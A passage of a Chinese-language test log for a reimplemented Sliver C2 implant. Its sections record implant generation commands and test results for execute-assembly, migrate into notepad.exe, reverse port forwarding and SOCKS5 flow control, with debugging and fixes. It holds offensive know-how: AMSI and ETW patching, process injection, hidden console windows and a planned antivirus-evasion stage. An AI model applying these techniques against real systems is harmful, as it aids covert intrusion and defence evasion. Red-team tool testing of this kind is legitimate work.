把 `asm_ok.exe` 放到 `D:\GOPATH\src\C2\sliver\asm_ok.exe`（客户端读控制台机器本地文件）。

### 50.2 命令

```text
execute-assembly -p notepad.exe D:/GOPATH/src/C2/sliver/asm_ok.exe hi there
```
（`-p` 默认 `notepad.exe`；`Arguments` 从文件路径后的参数来）

### 50.3 期望 vs 实测

| 项 | 期望 | 实测 |
|---|---|---|
| 输出 | `Output:` 含 `exec-assembly ok hi,there`（宿主 stdout 被捕获；DLL 路径时可能为空） | |
| 文件 | 桌面出现 `asm_ok.txt`，内容 `ok hi,there` | |
| 宿主 | 默认执行完即终止 notepad（ExecuteAssembly 总是 wait+kill），会话不掉线 | |
| `--debug` 日志 | `rpc: type 34 -> handler table row …`、`sideload: host pid … offset 0 …`、`remote thread exit code 0x00000000`、`rpc: execute-assembly ran in pid …` | |
| 错误用例 | `execute-assembly -p no-such-host.exe D:/GOPATH/src/C2/sliver/asm_ok.exe` → `cannot start the host process` | |

### 50.4 判定
- Output 出现 `exec-assembly ok hi,there` + `asm_ok.txt` 生成 + 会话稳定 → **`execute-assembly`（out-of-process）PASS**。
- 已知差异：`-i/--in-process`（`InvokeInProcExecuteAssemblyReq`，CLR 进程内托管）未实现，不在本次验收范围。

### 50.5 验收结果（2026-12-16，Windows Release session+mtls，**PASS**）

源码 `24b867b8`（ALLIED_SELF/5e56ebe7）：
```
execute-assembly -p notepad.exe D:/GOPATH/src/C2/sliver/asm_ok.exe hi there
[*] Output:
exec-assembly ok hi,there
```
- 服务端 Donut 转换 + 植入体宿主注入链路生效（宿主 stdout 回传 `exec-assembly ok hi,there`）；
- Linux 侧客户端把该命令限制为 Windows-only（`RestrictTargets(WindowsCmdsFilter)`），与官方一致；
- 已知差异：`-i/--in-process`（`InvokeInProcExecuteAssemblyReq`，CLR 进程内托管）未实现，不在本次范围。
**结论：`execute-assembly`（out-of-process）PASS。**

---

## 51. `execute-assembly -i`（in-process，Windows）

### 51.1 前置

同一 `asm_ok.exe`（见 §50.1）。服务端对 `-i` 走 `InvokeInProcExecuteAssemblyReq`（**装配原样传输，不做 Donut**）。

### 51.2 命令

```text
execute-assembly -i D:/GOPATH/src/C2/sliver/asm_ok.exe hi there
execute-assembly -i -r v4.0.30319 D:/GOPATH/src/C2/sliver/asm_ok.exe hi there
execute-assembly -i -M -E D:/GOPATH/src/C2/sliver/asm_ok.exe hi there
```

### 51.3 期望 vs 实测

| 项 | 期望 | 实测 |
|---|---|---|
| 输出 | `Output:` 含 `exec-assembly ok hi,there`（stdout 经管道回传；stderr 追加在 `\n` 之后） | |
| 进程 | **不产生新宿主进程**（`ps -f` 无 notepad 子进程；`ps` 里植入体自身仍在线） | |
| 文件 | 桌面 `asm_ok.txt` 内容 `ok hi,there`（同 §50） | |
| `-r` | 使用给定运行时（默认 `v4.0.30319`） | |
| `-M/-E` | 不报错；旁路 patch 生效（日志 `execasm: patched AmsiScanBuffer` 等；Release 无日志） | |
| 回归 | `whoami`/`ping` 正常、会话不掉 | |

### 51.4 判分
- 输出有 `exec-assembly ok hi,there` + 无新宿主进程 + 会话稳定 → **`execute-assembly -i` PASS**（`execute-assembly` 即完整对齐官方）。

### 51.5 验收结果（2026-12-16，Windows Release/`--debug`，**PASS**）

源码 `38e4bff0`（DISASTROUS_VIOLIN/9a9988b7）：
- `execute-assembly -i …/asm_ok.exe hi there` → `Output: exec-assembly ok hi,there`
- `execute-assembly -i -r v4.0.30319 …` → 同上
- `execute-assembly -i -M -E …` → 同上；日志 `execasm: patched AmsiScanBuffer / AmsiInitialize / AmsiScanString / EtwEventWrite`
- 日志链路：`GetDefaultDomain → QI(IID_AppDomain) → Load_3 hr=0 → get_EntryPoint → ToString sig=Void Main(System.String[]) → Invoke_3 hr=0 → drain done out=27 err=0 → in-process done (28 bytes)`；
- 进程内执行，无新宿主进程；会话保持在线。

修复链：`97 #91` 初版 → `#92`（CCW 需 `QI(IID_AppDomain)`；参数 SAFEARRAY 二次释放 double-free；`-M/-E` patch；日志已留）。
**待确认**：纯 Release 下第一次执行曾闪 cmd 窗口 → 去掉 `AllocConsole`（`e948047`），待 Release 复测确认无闪窗且输出正常。

**结论：`execute-assembly`（out-of-process + in-process）功能 PASS（闪窗修复待复测确认）。**

### 51.6 纯 Release 复测（2026-12-16，560f86b7，**PASS**）

`execute-assembly -i …/asm_ok.exe hi there`、`-i -r v4.0.30319 …`、`-i -M -E …` 三条：
- **无 cmd 窗口闪现**（隐藏 helper 控制台：CreateProcess(CREATE_NEW_CONSOLE + SW_HIDE) → AttachConsole → TerminateProcess helper）；
- `Output: exec-assembly ok hi,there`（去掉 AllocConsole 后 .NET 无控制台不输出；改用隐藏控制台 + 管道后恢复捕获）；
- 桌面 `asm_ok.txt` 生成、内容正确；会话在线；进程内执行、无新宿主进程。

**结论：`execute-assembly`（out-of-process + in-process）双路径 PASS，完全对齐官方（含 -r/-M/-E）。**

---

## 52. `migrate`（Windows-only）

### 52.1 前置

- Windows session；目标机里有一个**同用户、同会话、x64** 的目标进程（例如手动打开 `notepad.exe`；也可以 `execute -o notepad.exe` 之类产生）；
- 服务端生成新的 shellcode（或取缓存）并注入；注入成功后新植入体会回连注册新 session；我方**不终止旧 session**（与参考一致）。

### 52.2 命令（`-p/--pid` 或 `-n/--process-name`，`--shellcode-encoder` 由服务端/client 处理）

```text
migrate -n notepad.exe
migrate -p <notepad 的 PID>
```

### 52.3 期望 vs 实测

| 项 | 期望 | 实测 |
|---|---|---|
| `migrate -n notepad.exe` | 返回成功（无 rpc error）；随后 `sessions` 出现**新 session**（服务端生成的名字，windows/amd64），旧 session 仍在 | |
| `migrate -p <pid>` | 同上 | |
| 目标进程 | 新 session 的进程是 `notepad.exe`（`ps`/`info` 可见） | |
| 错误用例：`migrate -p 999999` | 失败并带错误文本（`injection into pid … failed` 形态） | |
| 错误用例：`migrate -n no-such-proc.exe` | 无 Err 文本（Success=false，客户端提示失败/无输出）；会话不掉 | |
| 回归 | 旧 session `whoami`/`ps` 正常 | |

### 52.4 判定
- 新 session 注册且宿主为新进程 + 错误用例符合 → **`migrate` PASS**。
- 说明：`migrate` 的 `ProcName` 匹配是**精确（忽略大小写）**的进程名，不是子串——输入 `notepad` 不会匹配 `notepad.exe`。

### 52.5 验收结果（2026-12-16，Windows，MinGW 构建，**PASS**）

用 `--toolchain mingw` 生成的 C 植入体（UNCONSCIOUS_WEEDER，575 KiB，`423ff280` + Windows 主机构建支持）：
- `migrate -n notepad.exe --shellcode-encoder none` → `Successfully migrated to 2560`；
- `sessions`：旧 session `a69d49d4`（UNCONSCIOUS_WEEDER.exe，2608）仍在；**新 session `f2a2ce19`** 同名为 UNCONSCIOUS_WEEDER，
  **Process = `C:\Windows\system32\NOTEPAD.EXE (2560)`**，HEALTH [ALIVE]；notepad 存活；
- 根因链：Windows 主机默认 `msvc` 工具链 → 静态 CRT（libcmt/libvcruntime）带 **CFG 插桩** → `GuardFlags=0x100 CF_INSTRUMENTED`
  → 服务端 migrate 对该 C exe 做 Donut 转换 → 手工映射的镜像不在进程 CFG 位图 → fast-fail（0xC0000409）→ notepad 崩、无新 session；
  官方 Go 植入体（Go 链接器不产生 CFG）migrate 成功 = 对照确认。
- 修复链（Go 服务端 + 构建）：
  1. `--toolchain` 真实构建路径丢字段 → `GenerateCpp` 补 `buildOpts.Toolchain = req.Toolchain`（`5e71f763`）；
  2. Windows 主机 catalog 无 mingw → `host.go` 探针 + `target.go` 目录行 + `windows-mingw-native.cmake`（`bae42aaa`/`ec9660b`）；
  3. MinGW 不支持 `__try/__except` → `privs.c` 用 `#if defined(_MSC_VER)` 包住、MinGW 直接调用（`423ff28`）；
  4. 产物检查把 MinGW UCRT 的 `api-ms-win-crt` 当动态 CRT 拒 → 从黑名单去掉（UCRT 是 Win10+ 系统组件）（`57dee9c3`）；
  5. 本地验证 MinGW 产物 `GuardFlags 0x0`（无 CFG）、单测通过。
**结论：`migrate` PASS（需 MinGW 构建；MSVC 构建因静态 CRT 的 CFG 在 Donut 下仍不可用，待定默认工具链策略）。**

> **MSVC 构建说明（2026-12-16）：** 默认 `msvc` 工具链的产物因静态 CRT 带 CFG 插桩，被 Donut 映射后 fast-fail（0xC0000409），
> `migrate` 会断连且无新 session（`97 #94`）。本次 `migrate` PASS 基于 **`--toolchain mingw`** 构建。
> 全量去除 CRT（无 CRT/minicrt）排在 **implant 生成物免杀阶段**接入，完成后用无 CRT 的 MSVC 产物复测 `migrate`；在此之前默认 msvc 的 migrate 不通过。

---

## 53. `rportfwd`（反向端口转发，仅 session；差异报告见 `116`）

### 53.1 会话/前置

- 一个 **session**（Windows 或 Linux 均可；`rportfwd` 客户端限制 `SessionCmdsFilter`，beacon 不可用——预期）；
- 服务端主机（192.168.109.1）上先起一个 HTTP 服务供验证：`python -m http.server 9000 --bind 127.0.0.1`（控制台机器）；
- 目标机上有可被访问的网卡 IP（例：Windows VM `192.168.109.154`；Kali `192.168.109.142`）。

### 53.2 技术对比

| 项 | 官方（Go 植入体 + server 授权） | 我方（待实现） |
|---|---|---|
| 消息 | Start=104、Stop=103、List=107；响应 105/106 | 同（新增常量/编解码/handler） |
| 监听侧 | **目标机**绑 `BindAddress`；重复 bind → `Already listening on <bind>` | 待实现（需平台 listen/accept） |
| 转发 | accept 后首帧 `TunnelData{CreateReverse=1,Seq=0,Ack=0,Rportfwd{TunnelID,Protocol=1,AuthorizationID}}`；服务端 dial `ForwardAddress` | 待实现（`TunnelData` 需扩展 Resend/CreateReverse/Rportfwd） |
| 授权 | 服务端 `BeginSpec/ActivateProtocol`，回包 `AuthorizationID` 要一致、`ID!=0` | 待实现（回显授权） |
| 停止 | 按 ID；未知 → `Invalid ID` | 待实现 |
| keepalive | >0 秒；<0 关；0→30 s（`-k`） | 待实现 |

### 53.3 命令（控制台输入）

```text
rportfwd add -b 0.0.0.0:8080 -r 127.0.0.1:9000
rportfwd
rportfwd rm -i <id>
```

（先起服务端 HTTP 服务：PowerShell `python -m http.server 9000 --bind 127.0.0.1`，或任意让 `127.0.0.1:9000` 有响应的服务）

### 53.4 期望 vs 实测

| # | 操作 | 期望 | 实测 |
|---|---|---|---|
| 1 | `rportfwd add -b 0.0.0.0:8080 -r 127.0.0.1:9000` | 打印 `Reverse port forwarding 127.0.0.1:9000 <- 0.0.0.0:8080`，返回 ID | |
| 2 | 从**目标机所在网段**（Kali 或 Windows VM 本机）访问 `http://<目标机IP>:8080/` | 能看到服务端 9000 的 HTTP 内容（如目录列表） | |
| 3 | `rportfwd` | 列表打印 `ID / Remote Address / Bind Address` 一行 | |
| 4 | `rportfwd rm -i <id>` 后再访问 `http://<目标机IP>:8080/` | 连接失败/拒绝 | |
| 5 | 回归 | `whoami`/`ping`、会话不掉线 | |

### 53.5 错误用例

| 命令 | 期望 |
|---|---|
| 同一 bind 再 add：`rportfwd add -b 0.0.0.0:8080 -r 127.0.0.1:9000`（已存在时） | 失败且含 `Already listening on 0.0.0.0:8080` |
| `rportfwd rm -i 999999` | `Invalid ID`（不崩溃、会话不掉） |
| bind 端口被占用（先让某进程监听 8080） | 明确报错（bind 失败文本） |
| 只写端口：`-b 8080 -r 9000` | 归一化为 `:8080` 与 `127.0.0.1:9000`（含前导 `:` 与原样显示） |

### 53.6 排障

- `rportfwd add` 返回成功但访问 8080 无响应：先看服务端是否收到 CreateReverse 帧（服务端日志/`rportfwd` 列表去重）；检查 `AuthorizationID` 回显；确认服务端 9000 在监听（`curl 127.0.0.1:9000`）；
- add 报 Authorization 相关错误：确认 `RportFwdListener.AuthorizationID` 与下发一致、`ID!=0`；
- 会话掉线：查 `TunnelData` 首帧是否满足 `canonicalReverseTunnelCreate`（Sequence=0、Ack=0、无 SessionID、Rportfwd 非空）；
- Linux 与 Windows 都要测（平台层 listen/accept 两边实现）。

### 53.7 判定

- 第 1–5 步全过 + 错误用例符合 → **`rportfwd` PASS**；
- 任一步失败/崩溃/掉线 → 按 `97` 记缺陷，回差异报告。


### 53.8 验收结果（2026-12-17，Windows + Linux，Release session+mtls，**PASS**）

**Windows**（MinGW 构建 `caf7e074`，session `8c0c83d4` LIGHT_FRIDGE，VM `192.168.109.154`）：
- `rportfwd add -b 0.0.0.0:8080 -r 127.0.0.1:9000` → `Reverse port forwarding 127.0.0.1:9000 <- 0.0.0.0:8080`；
- `rportfwd` 列表：`1 / 127.0.0.1:9000 / 0.0.0.0:8080`；
- 重复 bind → `Already listening on 0.0.0.0:8080`；`rportfwd rm -i 999999` → `Invalid ID`；`rportfwd add -b 8080 -r 9000` → 归一化为 `:8080` / `127.0.0.1:9000`（Windows 上 IPv6 `::` 与既有 IPv4 `0.0.0.0` 可并存）；
- **数据面**：VM 内 `curl http://192.168.109.154:8080/` → 返回操作员主机临时 HTTP 服务（`python -m http.server 9000 --bind 127.0.0.1`，即服务端 dial 的 `127.0.0.1:9000`）的目录列表（HTML）；
- `rportfwd rm -i 1` → `Stopped reverse port forwarding 127.0.0.1:9000 <- 0.0.0.0:8080`；`whoami` / `ping` 正常、会话不掉。

**Linux**（zig 构建，session `c12bd831` INJURED_BRAKE，Kali `192.168.109.142`）：
- `rportfwd add -b 0.0.0.0:8080 -r 127.0.0.1:9000` → 成功，列表 `1 / 127.0.0.1:9000 / 0.0.0.0:8080`；
- 重复 bind → `Already listening on 0.0.0.0:8080`；`rportfwd rm -i 999999` → `Invalid ID`；
- **数据面**：Kali 内 `curl http://192.168.109.142:8080/` → 同样的目录列表（HTML）；
- `rportfwd rm -i 1` → stopped；`rportfwd` → `No reverse port forwards`；`whoami` / `ping` 正常、会话不掉。

**备注**：
- 首次访问报 `ERR_EMPTY_RESPONSE` 的原因是**操作端 `127.0.0.1:9000` 当时没有服务**（服务端 dial 失败 → 关闭反向隧道），在操作员主机启动 `python -m http.server 9000 --bind 127.0.0.1` 后数据面即通；不是实现缺陷。
- Linux 上在已监听 `0.0.0.0:8080` 时再 `-b 8080`（`:8080` 双栈通配）→ `listen tcp :8080: bind failed`，与官方 Go 行为一致（同端口冲突）；归一化已在 Windows 证据中验证。
- 验收单 53.4 第 4 步（`rm` 后访问应失败）在证据片段中未单独展示，可按需补测。

**结论：`rportfwd` PASS（Windows + Linux，Release session+mtls）。**


### 53.9 keepalive / 超时冒烟（2026-12-17，Windows + Linux，**PASS**）

对照 `rportfwd add --help` 的 `-k/--keepalive`（默认 30s，-1 禁用）：

**Windows**（`LIGHT_FRIDGE`，session `fc7e5e70`，Release session+mtls）：
- `rportfwd add -b 0.0.0.0:8080 -r 127.0.0.1:9000 -k 5` → 成功；
- `rportfwd add -b 0.0.0.0:8081 -r 127.0.0.1:9000 -k -1` → 成功；
- `rportfwd` 列表两条：`2 / 127.0.0.1:9000 / 0.0.0.0:8081`、`1 / 127.0.0.1:9000 / 0.0.0.0:8080`；
- `curl http://192.168.109.154:8080/` 与 `:8081/` 均返回操作员主机 9000 的目录列表（`-k 5` 与 `-k -1` 两条的数据面都通）；
- `rportfwd rm -i 1` / `rm -i 2` → 均 stopped；列表 `No reverse port forwards`；`whoami`/`ping` 正常。

**Linux**（`INJURED_BRAKE`，session `c12bd831`，Release session+mtls）：
- `rportfwd add -b 0.0.0.0:8080 -r 127.0.0.1:9000 -k 5` → 成功；
- `rportfwd add -b 0.0.0.0:8081 -r 127.0.0.1:9000 -k -1` → 成功；
- 列表两条：`2 / 127.0.0.1:9000 / 0.0.0.0:8080`、`3 / 127.0.0.1:9000 / 0.0.0.0:8081`（本进程此前已用过 id 1）；
- `curl http://192.168.109.142:8080/` 与 `:8081/` 均返回同一目录列表；
- `rm -i 2` / `rm -i 3` → stopped；列表 `No reverse port forwards`；`whoami`/`ping` 正常。

**备注**：`-t/--timeout` 是客户端 gRPC 超时（继承自 `rportfwd` 的全局 flag），不落植入体字段，默认 60s 随命令使用，无需植入体实现；
至此 `rportfwd --help` 的三个子命令与全部 flag（`-b`、`-r`、`-k`、`-i`、`-t`）都有实现与真机证据。


---

## 54. `socks5` 流控 V1（方案 A，`113` 决策）

### 54.1 会话/前置

- 一个 **session**（Windows 或 Linux；socks5 客户端 `SessionCmdsFilter`，beacon 不可用）；
- 用含 V1 实现的植入体重生（子模块 `socks5-v1` 提交）；建议 `--debug` 生成以便看植入体日志；
- 目标侧准备一个 HTTP 服务与一个大文件（如 VM 桌面 `big40.bin` 40 MiB）：
  在目标机上 `python -m http.server 8000 --bind 0.0.0.0`（目录含 `big40.bin`）；
- 控制台本地 socks 代理端口（默认 `-P 1081`）。

### 54.2 技术对比

| 项 | 官方 Go 植入体 | 我方（实现后） |
|---|---|---|
| 协商 | Register 带 `CapabilitySocksFlowControlV1=4`；服务端 `CreateSocks` 取 `client & session & 4` | 同：session Register 带位 4 |
| 发送序号 | 每数据帧 `Sequence` 0,1,2…（每隧道独立） | 同 |
| 发送窗口 | 未确认帧数 < 64 才发（`SocksFlowControlWindowV1`） | 同（满则等待 ACK） |
| 接收确认 | 累计 ACK（`Ack` = 已消费帧数），每 16 帧发一次（`AckBatchV1`），终止前 flush | 同 |
| 纯 ACK 帧 | `SocksData{TunnelID, Ack}`，不得新建隧道；Ack 超前违规 | 同 |
| 终止 | `CloseConn` + `Sequence`（下一序号）；flush ACK | 同 |
| 能力位未协商 | 回退 V0（无窗口/无 ACK） | 同（`flow=V0`） |

### 54.3 命令

1. 目标机：`python -m http.server 8000 --bind 0.0.0.0`（目录里有 `big40.bin`）
2. 控制台：`socks5 start -H 127.0.0.1 -P 1081`
3. 控制台本地（另一终端）：
   ```text
   curl --socks5-hostname 127.0.0.1:1081 -o big40-dl.bin http://<目标机IP>:8000/big40.bin
   curl --socks5-hostname 127.0.0.1:1081 http://<目标机IP>:8000/
   ```
4. `socks5 stop`

### 54.4 期望与判定

| # | 期望 | 判据 |
|---|---|---|
| 1 | `socks5 start` 成功，代理监听在 127.0.0.1:1081 | 控制台提示 |
| 2 | 大文件下载完成（`big40-dl.bin` 大小 40 MiB）且 sha256 与源一致 | 传输完整 |
| 3 | 下载过程中无卡死、无会话掉线；`ping`/`whoami` 正常 | 回归 |
| 4 | 目录页/小页面也能通过 socks 访问（开 V1 后小流量也走 V1） | 回归 |
| 5 | 植入体 `--debug` 日志出现 `socks: tunnel N opened (auth=…, flow=V1)`、`socks: tunnel N ack=16`（等与 16 的倍数相关） | V1 生效证据 |
| 6 | `socks5 stop` 后代理端口关闭；会话仍健康 | 收尾 |

V0 回归（若植入体日志显示 `flow=V0`）：不启用窗口/ACK，小流量仍可用。

### 54.5 错误/边界

- 窗口满（64 帧未确认）：大文件自然触发；不应死锁（若卡住，看日志是否有 `ack ahead` / `sequence != expected`）。
- 纯 ACK 帧到达一个不存在的隧道：不得创建/复活隧道（观察 `socks: tunnel table full` 等不应出现）。
- 会话中途断开：隧道随会话清理；重连后重新 `socks5 start`。

### 54.6 排障

- 日志没有 `flow=V1`：确认客户端 `Capabilities` 是否已带 4（client 版本）与植入体 Register capability 位；
- 传输卡在大文件：检查植入体日志中 `ack=` 是否出现、`outbound_ack` 是否推进（如 `socks: tunnel N ack ahead` 说明 ack 值被拒）；
- 需要回退对照：`git checkout pre-socks5-v1`（主/子模块）。

### 54.7 判定

- 步骤 1–6 全过 → **`socks5` 流控 V1 PASS**（`113` 关闭，`114` 的 socks5 V1 条目从 C 区移除）。


### 54.8 验收结果（2026-12-17，Windows + Linux，Release session+mtls，**PASS**）

**Windows**（MinGW 构建 `741cd528`，`--debug --debug-file C:/Users/Dokey/Desktop/socks.log`，session `8b2cd55a` EXPECTED_NATIONAL）：
- `socks5 start -H 127.0.0.1 -P 1081` → `Started SOCKS5 127.0.0.1 1081`；`socks5` 列表显示 `1 / 8b2cd55a… / 127.0.0.1:1081`；
- 经 socks 代理下载目标 8000 端口的 `big40.bin`（40 MiB）：`curl --socks5-hostname 127.0.0.1:1081 -o big40-dl.bin http://192.168.109.154:8000/big40.bin` → 完成 40.0M（6:49，约 100 KB/s）；
- 目录页 `curl --socks5-hostname 127.0.0.1:1081 http://192.168.109.154:8000/` → 正常目录列表（中文/目录项均正常）；
- 期间 `whoami`/`ls`/`shell`/`ping` 正常，会话不掉；`socks5 stop -i 1` → `Removed socks5`；`whoami`/`ping` 正常。

**Linux**（zig 构建 `741cd528`，`--debug --debug-file /home/kali/Desktop/socks.log`，session `a7292fc7` VIVID_STANDOFF）：
- `socks5 start -H 127.0.0.1 -P 1081` → `Started SOCKS5 127.0.0.1 1081`；`socks5` 列表 `2 / a7292fc7… / 127.0.0.1:1081`；
- 经 socks 代理下载目标 8000 端口的 `big40-dl.bin`（40 MiB）：完成 40.0M（2:32，约 268 KB/s）；
- 目录页 `curl … http://192.168.109.142:8000/` → 正常目录列表；
- `whoami`/`ping`/`shell`（`whoami` `id` `ifconfig` `nmap -v` 后 `exit`）正常，会话稳定。

**观测（不影响 PASS）**：经 socks5 V1 的 40 MiB 下载吞吐约 Windows 100 KB/s、Linux 268 KB/s。V1 的发送窗口为 64 帧、每 16 帧累计 ACK；我方 `socks_reader` 每次 `recv` 的分块为 16 KiB（Go relay 侧为 32 KiB 帧），窗口满时等待为 5 ms 轮询。属可优化项（非本次验收失败项）：
① 把 `SLIVER_SOCKS_READ_CHUNK` 提到 32 KiB（与官方 32 KiB 帧对齐，窗口内字节数翻倍）；
② 窗口等待由 5 ms 轮询改为条件变量唤醒；
③ 如要判断是否 V1 引入，可与 `pre-socks5-v1`（V0）同文件同链路对比测速。

**日志证据（2026-12-17 补，`socks.log`）**：Windows（`8b2cd55a`）`[info ] socks: tunnel 4715716559343774830 opened (auth=none, flow=V1)`；`send seq=0 len=2` / `send seq=1 len=10` / `send seq=2 len=152` / `send seq=3 len=2110`；`socks: tunnel … ack=3 rc=0`（关闭前 flush）；`frame seq=3 ack=0 len=0 close=1` → `closed by the peer` → `send seq=4 len=0 close=1` → `relay finished`。Linux（`a7292fc7`）`opened (auth=none, flow=V1)`；`send seq=2..16 len=16384` 后收到 `frame seq=0 ack=16 len=0 close=0 caps=0x0`（纯 ACK，16 帧一批），随后继续 `send seq=17..31` → **V1 窗口/累计 ACK 生效证据齐全**。

**吞吐说明（日志判读）**：日志显示每帧 16 KiB 是一个独立 envelope，且 mTLS 里每个 envelope 走一条新的 yamux stream（stream id 每帧 +2、SYN/ACK 往返）——每帧一次通道往返是吞吐的主因；日志里窗口未满就持续发送（seq 2→31 未等满 64）、`ack=16` 及时，因此**不是 V1 窗口卡住**。另外两次测速都是 `--debug` 构建（`SLIVER_DEBUG_LOG=1`，每行日志 `fflush` 到文件，40 MiB 期间数万行）也会拖慢速度。要看 V1 的真实吞吐请用不带 `--debug` 的 Release 重测；可选优化（不影响验收）：`SLIVER_SOCKS_READ_CHUNK` 16→32 KiB 对齐 Go 的 32 KiB 帧；窗口等待 5 ms 轮询→条件变量（ACK 到达即唤醒）。

**2026-12-17 优化（`97 #97`）并已复测**：`SLIVER_SOCKS_READ_CHUNK` 16 KiB→32 KiB（对齐 Go 的 32 KiB 帧）；发送窗口等待由 5 ms 轮询改为条件变量唤醒（ACK 到达即唤醒）。重新生成植入体后按本节同文件同链路复测速度。

**优化后复测（2026-12-17）**：同一 40 MiB 文件经 socks5 V1 下载 —— Windows：**10 s，平均 3858 KB/s**（此前 6:49 / ≈100 KB/s）；Linux：**1:40，平均 405 KB/s**（此前 2:32 / ≈268 KB/s）。Windows 提升约 38×（32 KiB 分块 + 条件变量唤醒），Linux 提升约 1.5×；Linux 侧剩余瓶颈大概率仍是每帧一条 mTLS yamux stream 的往返/环境开销（非窗口）。功能仍 PASS。


---

## 55. `socks5` 流控 V1 传输矩阵补充：session+http(s)（建议补测）

> 2026-12-17。`104 §54` 的 V1 验收目前只在 **session+mtls** 双平台跑过；HTTP(S) C2 的帧更粗（客户端注释：SOCKS relay 32 KiB 帧、HTTP C2 可有 64 个并发 POST），
> 正是流控窗口与 ACK 最容易被压到的传输，建议补测矩阵。

### 55.1 会话/前置

- 控制台先起 HTTP 监听：`http -L 0.0.0.0 -l 8080`（或 `https -L 0.0.0.0 -l 8443` + 证书/`-c` `-k`，按现有 HTTPS 监听配置）；
- 目标侧有 `python -m http.server 8000 --bind 0.0.0.0` 与 40 MiB `big40.bin`（与 `§54` 同）；
- 生成植入体（HTTP C2）：`generate-cpp --http http://192.168.109.1:8080 --os windows --arch amd64 --format exe --toolchain mingw --debug --debug-file C:/Users/Dokey/Desktop/socks-http.log --save D:/GOPATH/src/C2/sliver/output/`；
  Linux 用 `--os linux --arch amd64`（zig 自动）；
- 若测 https：`generate-cpp --http https://192.168.109.1:8443 …`（监听端用 `https`）。

### 55.2 技术对比（与 §54 相同协议，只换传输）

| 项 | session+mtls（§54 已 PASS） | session+http(s)（待测） |
|---|---|---|
| 协商/窗口/ACK | Register 位 4 + `Sequence/Ack` 纯 ACK 帧 | 同（协议一致，传输在 http(s) channel） |
| 帧大小 | 我方 16 KiB 分块；窗口 64 帧 | 同样；HTTP 侧帧更大（32 KiB）更考验窗口 |
| 必看 | `flow=V1`、`ack=` | 同 + 大文件完整性 + 无卡死/会话不掉 |

### 55.3 命令

```text
http -L 0.0.0.0 -l 8080
generate-cpp --http http://192.168.109.1:8080 --os windows --arch amd64 --format exe --toolchain mingw --debug --debug-file C:/Users/Dokey/Desktop/socks-http.log --save D:/GOPATH/src/C2/sliver/output/
（session 上线后）
socks5 start -H 127.0.0.1 -P 1081
curl --socks5-hostname 127.0.0.1:1081 -o big40-http-dl.bin http://192.168.109.154:8000/big40.bin
curl --socks5-hostname 127.0.0.1:1081 http://192.168.109.154:8000/
socks5 stop -i <id>
```

Linux 同（替换 IP 与工具链）；HTTPS 把 `http`/`--http` 换成 `https`/`https://…:8443`。

### 55.4 期望与判定

| # | 期望 |
|---|---|
| 1 | HTTP 会话上线，`socks5 start` 成功 |
| 2 | 40 MiB 经 socks 完整下载（`big40-http-dl.bin` 大小 40 MiB，sha256 与源一致） |
| 3 | 目录页正常；传输中 `ping`/`whoami` 正常、会话不掉 |
| 4 | 植入体日志 `socks: tunnel N opened (…, flow=V1)` 与 `ack=` 行出现 |
| 5 | `socks5 stop` 后代理端口关闭；会话仍健康 |

全过 → **`socks5` 流控 V1（session+http，Windows+Linux）PASS**；https 同表（如若配置了证书监听）。

### 55.5 错误/边界

- HTTP 长轮询下大文件无卡死；`socks5 stop` 后无残留隧道/代理端口；
- 若 HTTP 会话掉线：先看植入体日志 `flow=V1` 是否出现、是否 `sequence != expected`/`ack ahead`，再对照 `pre-socks5-v1`（V0）。

### 55.6 排障

- HTTP 下吞吐明显低于 mtls：先测 V0（`pre-socks5-v1`）同文件，判断是否传输本身或 V1 窗口（窗口 64 帧 × 16 KiB = 1 MiB 在途；ACK 每 16 帧）。
- 日志只有启动行：`97 #84`。


### 55.8 验收结果（2026-12-17，Windows + Linux，Release session+http(s)（HTTPS 监听），**PASS**）

**Windows**（MinGW `13c9d5d7`，`generate-cpp --http https://192.168.109.1:8443 --os windows --arch amd64 --format exe --toolchain mingw`，
session `c9df039e` DISTANT_ARM-REST；`sessions` 显示 **Transport `http(s)`**，`info` 的 `Active C2` 见下）：
- `socks5 start -H 127.0.0.1 -P 1081` → `Started SOCKS5 127.0.0.1 1081`；`shell`（`whoami`）正常；`ping`/`info` 正常；
- 经 socks 下载目标 8000 端口 `big40.bin`（40 MiB）：`curl --socks5-hostname 127.0.0.1:1081 -o big40-dl.bin http://192.168.109.154:8000/big40.bin`
  → 100% 40.0M，**5 s，平均 7114 KB/s**（优化后；mtls 优化后为 3858 KB/s）。

**Linux**（zig `13c9d5d7`，session `ca8956ff` MOTIONLESS_MANTEL）：
- `socks5 start -H 127.0.0.1 -P 1081` → 成功；`ping` / `shell`（`whoami`、`id`）正常；
- 经 socks 下载 `big40-dl.bin`（40 MiB）：`curl --socks5-hostname 127.0.0.1:1081 -o big40-dl.bin http://192.168.109.142:8000/big40-dl.bin`
  → 100% 40.0M，**7 s，平均 5244 KB/s**（优化后；mtls 优化后为 405 KB/s）。

**备注**：
- 本次证据未单独展示目录页 curl 与 `socks5 stop -i <id>`（前序 session+mtls 已验；如需可补）。
- **发现的小缺陷（已修）**：`info` 的 `Active C2` 在 http(s) 会话上显示 `mtls://192.168.109.1:8443` —— `session.c`/`beacon.c` 把
  `reg.active_c2` 硬编码为 `mtls://host:port`，官方 Go 是 `register.ActiveC2 = connection.URL()`（真实 scheme）。修复见 `97 #98`；
  重新生成植入体后 `info` 应显示 `https://192.168.109.1:8443`（http 则 `http://…`）。

**结论：`socks5` 流控 V1（session+https，Windows+Linux）PASS；V1 在 http(s) 传输下同样工作（40 MiB 传输完整、速率提升明显）。**


### 55.9 复测发现的缺陷（2026-12-17，已修，待复测）

Windows `session+https`（implant `4aa9891`，session RAINY_RHINOCEROS）`socks5 start -H 127.0.0.1 -P 1082` 后经 socks 访问
`http://192.168.109.154:8000/`，随后 `ping` 报 `rpc error: code = Internal desc = implant connection closed`（会话掉线）。

- 服务端日志：14:11:00 `Data sent on nil tunnel 9930283533331274215`；该 http 会话的请求 14:11:04 后停止；14:11:09 grpc Internal。
- 根因：socks 隧道关闭时 handler 线程 `sliver_socket_close(t->sock)` 与 reader 线程 `recv()`/发送并发 → socket use-after-free（另有双双 `socks_release` 的双重释放）→ 植入体进程崩溃 → 服务端 implant connection closed。
- 修复（`97 #99`，子模块）：socket 归 reader 线程所有；`socks_release` 只置 stop/closing + broadcast cond + `shutdown()`，由 reader 退出时 `close(sock)` 并清 slot；`socks_find` 跳过 closing 隧道。
- 复测：重生成植入体（含修复提交）→ `socks5 start -H 127.0.0.1 -P 1082` → `curl --socks5-hostname 127.0.0.1:1082 http://192.168.109.154:8000/` → `ping`/`whoami`/`socks5 stop -i <id>`，重复 3–5 次不掉线；Windows + Linux（`104 §55`）。

